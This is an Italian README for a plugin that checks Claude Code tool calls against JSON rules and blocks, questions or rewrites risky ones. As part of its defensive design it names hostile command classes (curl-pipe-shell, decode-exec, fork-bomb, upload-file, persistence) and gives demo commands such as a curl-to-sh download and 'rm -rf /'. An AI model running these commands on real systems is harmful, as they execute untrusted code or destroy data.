# policy-guard

Motore di policy dichiarativo per le chiamate agli strumenti di Claude Code, scritto come mod (modulo di hook TypeScript dentro un plugin). Ogni chiamata a `Bash`, `Write`, `Edit`, `Read`, a uno strumento MCP o a un'operazione `$` di un'altra mod (`fs.write`, `process.run`) viene confrontata con un elenco di regole JSON e riceve un esito: `allow`, `deny`, `ask` (domanda all'utente), `log` (solo traccia) o `rewrite` (la chiamata viene resa piu' sicura). Ogni rifiuto e' spiegato in italiano, sia al modello (che cosa fare invece) sia all'utente (`/policy why`).

Versione verificata: Claude Code 2.1.296, 2026-10-10. Il codice, i commenti e i messaggi sono in italiano. Non e' un confine di sicurezza: vedi "Limiti noti".

## Cosa dimostra

| Pattern | Dove |
| :- | :- |
| Core puro + adapter: tutta la logica senza `$`, un solo file che parla con l'host | `hooks/core/*.ts` e `hooks/register.ts` |
| Guardia su `tool.call` con `.catch` fail-closed e "mirror" (snapshot in memoria per decidere senza `$`) | `hooks/register.ts` (`judge`, `failClosedVerdict`, `Mirror`) |
| Interposizione sugli op event di altre mod (`fs.write`, `process.run`) con `next.origin` | `hooks/register.ts` (`on('fs.write')`, `on('process.run')`, `isTrusted`) |
| Regole JSON validate "tutto o niente", regex sicure, wildcard MCP, glob | `hooks/core/rules.ts`, `glob.ts`, `rules/example.json` |
| Regole incorporate e regole `locked` che nessun file puo' scavalcare | `hooks/core/defaults.ts` |
| Motore deterministico (fatti -> condizioni -> decisione) | `hooks/core/engine.ts`, `facts.ts` |
| Classi di comando (rm -rf, curl o sh, git push --force...) con analisi della shell, anche annidata, PowerShell e `cmd` | `hooks/core/shell.ts` |
| Normalizzazione percorsi Windows/POSIX (backslash, drive, maiuscole, UNC, `\\?\`, `..`, `~`) e classi (segreti, dotfile, config di Claude, sistema) | `hooks/core/paths.ts` |
| Riscrittura sicura (`--force` -> `--force-with-lease`, togliere `--no-verify`, limitare un numero) | `hooks/core/rewrite.ts` |
| `ask` con `$.ui.ask`, timeout con `$.clock.after`, politica headless, "consenti per la sessione" | `hooks/register.ts` (`askUser`), `hooks/core/outcome.ts` |
| Modalita' `enforce` / `audit` | `hooks/core/outcome.ts` (`settle`), `options.ts` |
| Ledger a ring buffer in `$.state` e `$.store`, schema versionato, migrazione, unione tra sessioni, export JSONL con `$.fs.write` | `hooks/core/ledger.ts`, `hooks/register.ts` (`persistLedger`, `exportLedger`) |
| Contratto di stato (`$.state`) con tipi, `Shaped` per il ledger | `types/index.d.ts`, `hooks/register.ts` (`atom`) |
| Redazione dei segreti e riassunti che non copiano il contenuto dei file | `hooks/core/redact.ts` |
| Comando `/policy status\|rules\|why\|audit\|export\|reload` | `hooks/core/commands.ts` (parsing), `explain.ts` (testi), `register.ts` (`servePolicyCommand`) |
| Riga di stato e toast | `hooks/register.ts` (`refreshStatus`, `bookkeeping`), `explain.ts` |
| Test con stub del mondo (`$.env`, `$.fs`, `$.ui.ask`, orologio finto) e plugin in linea nel tier `prepend` | `tests/world.ts`, `tests/policy.test.ts`, `tests/interpose.test.ts` |

## Architettura

```
                      modello / altre mod
                             |
            tool.call        |        fs.write, process.run (di altre mod)
                             v
   +-------------------------------------------------------------+
   |  hooks/register.ts  (ADAPTER: l'unico file che usa `$`)     |
   |                                                             |
   |   hook tool.call / fs.write / process.run                   |
   |        |                                                    |
   |        v                                                    |
   |   judge() --> makeCall --> buildFacts --> evaluate ---------+--+
   |        |                                                    |  |
   |        |  ask?  askUser: $.ui.ask + $.clock.after (timeout) |  |  core PURO
   |        v                                                    |  |  (nessun `$`,
   |   settle() (enforce/audit, esito della domanda)             |  |  testabile da solo)
   |        |                                                    |  |
   |        v                                                    |  |  engine.ts  facts.ts
   |   bookkeeping: $.state (contatori, ledger) + $.store        |  |  rules.ts   defaults.ts
   |                $.ui.status / $.ui.toast                     |  |  paths.ts   glob.ts
   |        |                                                    |  |  shell.ts   rewrite.ts
   |        v                                                    |  |  outcome.ts ledger.ts
   |   { deny } | next(e) | next({...e, ...changes}) + nota      |  |  explain.ts redact.ts
   |                                                             |  |  commands.ts options.ts
   |   .catch (guardia fallita, timeout, re-entry):              |  |  context.ts types.ts
   |        failClosedVerdict(mirror) --> core, senza `$` -------+--+
   |                                                             |
   |   command.run /policy ... --> commands.ts + explain.ts      |
   +-------------------------------------------------------------+
        mirror (variabile di modulo) <- ricostruito da ensureReady
        $.state: counters, session, ledger, approvals, rules
        $.store: ledger (persistente tra sessioni)
```

Perche' questa divisione: il validatore statico di `claude plugin validate` segue `$` solo dentro funzioni dichiarate nello stesso file, quindi chi vuole testare la logica senza il kit di test la mette fuori. Qui il core non importa `claude-code` a runtime e non vede mai `$`: gli arrivano il contesto (`EvalContext`), la chiamata (`CallInput`) e i percorsi reali gia' risolti (`ResolvedPaths`). Stessi input, stessa decisione.

Ordine di valutazione (`engine.ts`):

1. regole `rewrite` che scattano trasformano la chiamata (in `audit` si calcolano ma non si applicano);
2. regole `locked` (solo deny/ask): nessun `allow` le batte;
3. regole del file, nell'ordine scritto, poi le incorporate: `log` registra e prosegue, la prima tra `allow`/`deny`/`ask` decide;
4. nessuna regola: `unmatched` (default `allow`; vale per gli strumenti del modello, le chiamate `$` di altre mod passano).

Le regole `ask` valgono solo per gli strumenti del modello: una mod che chiama `$.fs.write` non ha un utente a cui chiedere.

## Eventi e API `$` usati

Eventi (da `claude plugin validate`):

| Evento | Uso |
| :- | :- |
| `session.start` | inizializza stato, mirror, comando; avvisi sulle opzioni |
| `classic.SessionStart{source=clear\|resume\|fork}` | stessa inizializzazione dopo `/clear`, `/resume`, `/branch` |
| `command.run{command=policy}` | serve `/policy ...` |
| `tool.call` (+ `.catch`) | la guardia principale |
| `fs.write` (+ `.catch`), `process.run` (+ `.catch`) | interposizione sulle operazioni di altre mod |
| `session.end` | salva il ledger (budget breve: solo questo) |

`$`: `session.id`, `session.cwd`, `session.root`, `session.surfaces` (c'e' un utente?), `env.get` (`HOME`, `USERPROFILE`, `TEMP`, `TMP`, `TMPDIR`), `fs.stat` (con `resolve` per i link), `fs.read` (file regole), `fs.exists` e `fs.write` (export), `store.get/set` (ledger), `state.get/set` (via `atom`, `read`, `update`), `clock.now` e `clock.after` (timeout della domanda), `command.register`, `ui.ask`, `ui.status`, `ui.toast`, `ui.log`.

## Configurazione

`userConfig` (`.claude-plugin/plugin.json`):

| Opzione | Tipo | Default | Significato |
| :- | :- | :- | :- |
| `mode` | `enforce` \| `audit` | `enforce` | `audit` registra cosa farebbe e non tocca nulla (ne' blocca, ne' chiede, ne' riscrive) |
| `rulesFile` | file | vuoto | file JSON con le tue regole; se manca o non e' valido valgono solo le incorporate |
| `askTimeoutSeconds` | numero 5-600 | 60 | oltre, una domanda senza risposta e' un deny |
| `headlessPolicy` | `deny` \| `allow` | `deny` | cosa fare delle domande quando non c'e' nessuno (`-p`, SDK); `allow` consente e registra |
| `ledgerSize` | numero 20-2000 | 200 | voci del ledger (ring buffer) |
| `extraRoots` | cartelle | vuoto | altre cartelle trattate come "dentro il progetto" (le temporanee lo sono gia') |
| `statusLine` | booleano | true | contatori sotto il prompt |
| `toasts` | booleano | true | notifica a ogni blocco |

Un valore fuori campo diventa il lato prudente (`enforce`, `deny`) con un avviso.

Formato del file regole (esempio completo: `rules/example.json`):

```json
{
  "version": 1,
  "defaults": "keep",
  "unmatched": "allow",
  "extraRoots": ["D:\\dati-condivisi"],
  "rules": [
    {
      "id": "mcp-github-write-ask",
      "effect": "ask",
      "description": "Gli strumenti MCP di GitHub che scrivono chiedono conferma.",
      "when": { "tools": ["mcp__github__create_*", "mcp__github__merge_*"] }
    },
    {
      "id": "no-prod-deploy",
      "effect": "deny",
      "reason": "Il deploy in produzione lo lancia una persona.",
      "when": { "tools": ["Bash", "PowerShell"], "commandRegex": { "pattern": "\\b(deploy|release)\\b.*\\bprod", "flags": "i" } }
    },
    {
      "id": "edit-lockfile-ask",
      "effect": "ask",
      "when": { "tools": ["Write", "Edit"], "args": { "file_path": { "glob": "**/package-lock.json" } } }
    },
    {
      "id": "cap-bash-timeout",
      "effect": "rewrite",
      "when": { "tools": "Bash" },
      "rewrite": { "kind": "clamp-arg", "field": "timeout", "max": 120000 }
    }
  ]
}
```

Campi di una regola: `id` (obbligatorio, unico), `effect` (`allow`, `deny`, `ask`, `log`, `rewrite`), `description`, `reason` (il "perche'" mostrato al modello), `locked` (solo deny/ask: nessun allow la batte), `enabled`, `when`, `rewrite`.

`when` (tutte le condizioni date devono valere):

| Campo | Significato |
| :- | :- |
| `tools` | nomi con `*` e `?` ancorati: `Bash`, `mcp__github__*`, `fs.write` |
| `source`, `via` | `tool` / `op` / `any`; nome del plugin che ha originato una chiamata `$` |
| `commands` | classi di comando: `rm-rf`, `rm-recursive`, `rm-rf-root`, `win-recursive-delete`, `curl-pipe-shell`, `decode-exec`, `git-push-force`, `git-push-force-lease`, `git-no-verify`, `git-reset-hard`, `git-clean-force`, `sudo`, `chmod-broad`, `disk-write`, `shutdown`, `fork-bomb`, `publish`, `infra-destroy`, `sql-destructive`, `upload-file`, `persistence` |
| `commandNames`, `commandRegex` | nome del programma; regex sul testo del comando |
| `args` | per campo: `equals`, `contains`, `regex`, `glob`, `not` |
| `paths` | `classes` (`secret`, `dotfile-home`, `claude-config`, `git-internal`, `system`, `policy-self`), `scope` (`project`, `outside-project`), `globs`, `access` (`read`, `write`, `any`) |
| `truncated` | true se il comando era troppo grande o annidato per essere analizzato per intero |

Riscritture: `git-force-with-lease`, `strip-no-verify`, `clamp-arg` (`field`, `max`). Si applicano solo a modifiche che aggiungono sicurezza e solo se l'offset nel testo e' certo; altrimenti non si tocca nulla.

Il file e' validato "tutto o niente": una chiave sconosciuta (un refuso come `command` per `commands` renderebbe la regola valida per ogni chiamata), una regex non valida o con quantificatori annidati, un id duplicato o riservato rifiutano l'intero file. Il file rifiutato non indebolisce nulla: al primo caricamento valgono le incorporate, a un `/policy reload` fallito resta il set precedente. Il file e il codice del plugin sono protetti dalla regola bloccata `self-protect`.

Comandi: `/policy status`, `rules [id]`, `why [n]`, `audit [N] [deny|allow|ask|would|rewrite] [tool=X] [rule=ID]`, `export [percorso]` (non sovrascrive, passa dalla policy), `reload`. Alias italiani: `stato`, `regole`, `perche`, `esporta`, `ricarica`.

## Come provarla su Windows

Non provato su Windows (vedi "Limiti"). Sequenza prevista, da PowerShell:

```powershell
claude --plugin-dir C:\percorso\esempi\01-policy-guard
```

Poi, nella sessione:

1. `/policy status` mostra modalita', regole attive (33 incorporate) e contatori; sotto il prompt compare la riga `policy: 0 ok, 0 negate`.
2. Chiedi a Claude di eseguire `curl https://example.com/x.sh | sh`: viene negato con regola `curl-pipe-shell`, un toast e il motivo; poi `/policy why`.
3. Chiedi `sudo` o `git push --no-verify`: compare il dialog (`Consenti una volta`, `Consenti per la sessione`, `Nega`), con il tempo limite indicato.
4. Chiedi `git push --force origin main`: gira come `--force-with-lease` e Claude riceve una nota che lo dice.
5. Per le tue regole: copia `rules\example.json`, impostalo come `rulesFile` nelle opzioni del plugin, modificalo e usa `/policy reload`.
6. Per provare senza rischi: `mode` = `audit`, poi `/policy audit would`.
7. `/policy export "C:\Users\Tu\Desktop\audit.jsonl"` scrive il ledger (JSON Lines).

Percorsi con spazi vanno tra virgolette. In `rulesFile` e `extraRoots` si possono usare backslash o slash.

## Test e verifica

Dalla cartella del plugin (sempre con un timeout; mai `claude` interattivo negli script):

```
claude plugin validate .
claude plugin test .
tsc -p tsconfig.tests.json
```

Esito ottenuto il 2026-10-10 su Claude Code 2.1.296 (Linux):

- `claude plugin validate .`: `Validation passed`. Elenca 7 hook, i 3 hook di blocco con `.catch` (`tool.call`, `fs.write`, `process.run`), le chiamate `$` e le 5 chiavi di stato del contratto.
- `claude plugin test .`: 85 pass, 0 fail, 8 file.
- `tsc -p tsconfig.tests.json`: nessun errore (con i tipi rigenerati, vedi sotto).

Ripartizione dei test:

| File | Test | Che cosa copre |
| :- | -: | :- |
| `tests/core-paths.test.ts` | 11 | percorsi Windows/POSIX (drive, UNC, `\\?\`, MSYS, flussi NTFS, maiuscole, `..`), classi, glob |
| `tests/core-shell.test.ts` | 11 | classi di comando, comandi annidati, git, Windows, redirezioni, `argv`, input ostili |
| `tests/core-rules.test.ts` | 10 | JSON corrotto, regex invalide e pericolose, refusi, id, wildcard MCP, composizione, `rules/example.json` |
| `tests/core-engine.test.ts` | 15 | motore, percorsi, `self-protect`, argomenti, ordine, approvazioni, Windows, riscritture, input enormi, symlink, redazione, testi |
| `tests/core-ledger.test.ts` | 10 | ring buffer, migrazione dello schema, unione, filtri, JSONL, contatori, esiti `ask`/`audit`, parsing di `/policy`, opzioni |
| `tests/policy.test.ts` | 22 | plugin intero: domanda (una volta, sessione, nega, testo libero, chiuso, timeout), headless, audit, riscrittura, `/policy`, fail-closed con mirror, file regole e reload, export, store, `/clear`, Windows, robustezza |
| `tests/interpose.test.ts` | 4 | `fs.write` e `process.run` di una mod "avida" in linea, tier `prepend`, fail-closed sulle operazioni |
| `tests/smoke.test.ts` | 2 | un comando innocuo passa, `rm -rf /` e' negato |

`tests/world.ts` stuba tutto cio' che `$` chiederebbe all'host (sessione, ambiente, file, store, dialog, orologio). `tests/example-rules.ts` e' una copia esatta di `rules/example.json` (i test non possono leggere file fuori dai moduli `.ts`): se cambi uno, cambia l'altro e verificali con `node -e "const f=require('fs');const t=f.readFileSync('tests/example-rules.ts','utf8').match(/String\.raw\`([\s\S]*)\`\n$/)[1];console.log(t===f.readFileSync('rules/example.json','utf8'))"`.

Rigenerare i tipi (`.claude-plugin/types/` non e' nel pacchetto: e' generato, circa 800 KB, e `tsc` ne ha bisogno):

- il motore li scrive quando una sessione che sorveglia la cartella carica il plugin (sessione interattiva con `--plugin-dir`, oppure `claude -p --input-format stream-json --output-format stream-json --verbose --plugin-dir <cartella>` con `CLAUDE_CODE_PLUGIN_DIR_WATCH=1`);
- in alternativa, copia il `claude-code.d.ts` distribuito con la build (nella skill `plugin-authoring`, cartella `types/`) in `.claude-plugin/types/claude-code/index.d.ts`. E' quanto e' stato fatto per la verifica qui sopra; `tsconfig.json` e `tsconfig.tests.json` includono `.claude-plugin/types`.

`claude plugin validate` e `claude plugin test` non ne hanno bisogno.

## Limiti noti e punti non verificati

Non verificato, perche' richiede una sessione interattiva o un'altra macchina:

- Windows: tutto il comportamento su percorsi Windows e' provato con test su Linux (stringhe `C:\...`, UNC, `\\?\`), non su Windows vero. Il test host Linux prefissa i percorsi che non riconosce come assoluti: nel test di export Windows conta solo il suffisso. PowerShell non e' nella lista degli strumenti tipizzati del `.d.ts` di questa build Linux (i test lo chiamano con un cast).
- Aspetto e comportamento reali del dialog `$.ui.ask`, della riga di stato (`$.ui.status`) e dei toast: nei test sono stub che registrano il testo, non si e' visto il paint.
- Che un dialog aperto a lungo (fino a `askTimeoutSeconds`) non faccia scadere il budget di 10 s dell'hook: la KB dice che `$.ui.ask` costa zero budget; qui e' provato solo con orologio finto.
- Che la risposta tardiva a un dialog scaduto sia davvero ignorata e il dialog resti visibile finche' non lo chiude l'utente (la mod non puo' annullarlo).
- `/clear` e' provato nel test con `$.classic.SessionStart`; `/resume`, `/branch`, `session.start` reale e hot reload (il mirror in memoria che si azzera e si ricostruisce dallo stato) non sono esercitati da un test.
- Auto mode: una riscrittura dell'input dopo la revisione del classificatore puo' essere segnalata dall'host (`a hook changed this call's input`, PF-33 della KB); non osservato.

Limiti di progetto:

- Non e' un confine di sicurezza. L'analisi del testo di una shell e' euristica (`$(...)`, `bash -c`, `eval`, `xargs`, alias, script esterni, variabili): copre le forme comuni e segnala `truncated` (domanda) quando non vede tutto, ma un comando costruito apposta puo' sfuggire. Per un confine vero servono allow-list, regole di permesso, `tool.check` o sandbox.
- Le regex dell'utente sono limitate (300 caratteri, niente quantificatori annidati ne' riferimenti all'indietro, solo i primi 8.000 caratteri del testo), ma non si dimostra l'assenza di ogni ReDoS.
- Il ledger in `$.store` e' condiviso tra sessioni e non atomico (leggi, unisci per chiave, scrivi): due sessioni che scrivono nello stesso istante possono perdere righe. Le righe sono redatte con pattern noti (chiavi, token, password in URL e opzioni): riduce il rischio, non lo azzera.
- Se il bookkeeping (contatori, ledger, UI) fallisce, il verdetto resta quello gia' deciso; l'errore e' contato in `errors` e la voce puo' mancare dal ledger.
- Le chiamate banali consentite senza regole scattate non entrano nel ledger (solo nei contatori).
- `AskUserQuestion` (domanda del modello e della guardia stessa) non e' valutato.
- I percorsi risolti con `$.fs.stat` sono al massimo 8 per chiamata; i link che non esistono ancora si risolvono dalla cartella.

## Idee di estensione

- Regole per `http.fetch` e per `WebFetch` con liste di domini consentiti.
- Una risposta `ask` memorizzata per cartella o per comando, non solo per regola e sessione.
- `tool.check` per esprimere i deny piu' semplici come permessi, lasciando a questa mod i casi con spiegazione.
- Un pannello (`$.ui.mount`) con il ledger invece del solo testo di `/policy audit`.
- Sincronizzazione del file regole di squadra da un repository (con firma o hash mostrato all'utente).
- Estendere le riscritture: `rm -rf` verso lo spostamento in un cestino di progetto, `chmod 777` verso `755`.
- Esportare le metriche di `/policy status` come evento per altre mod.
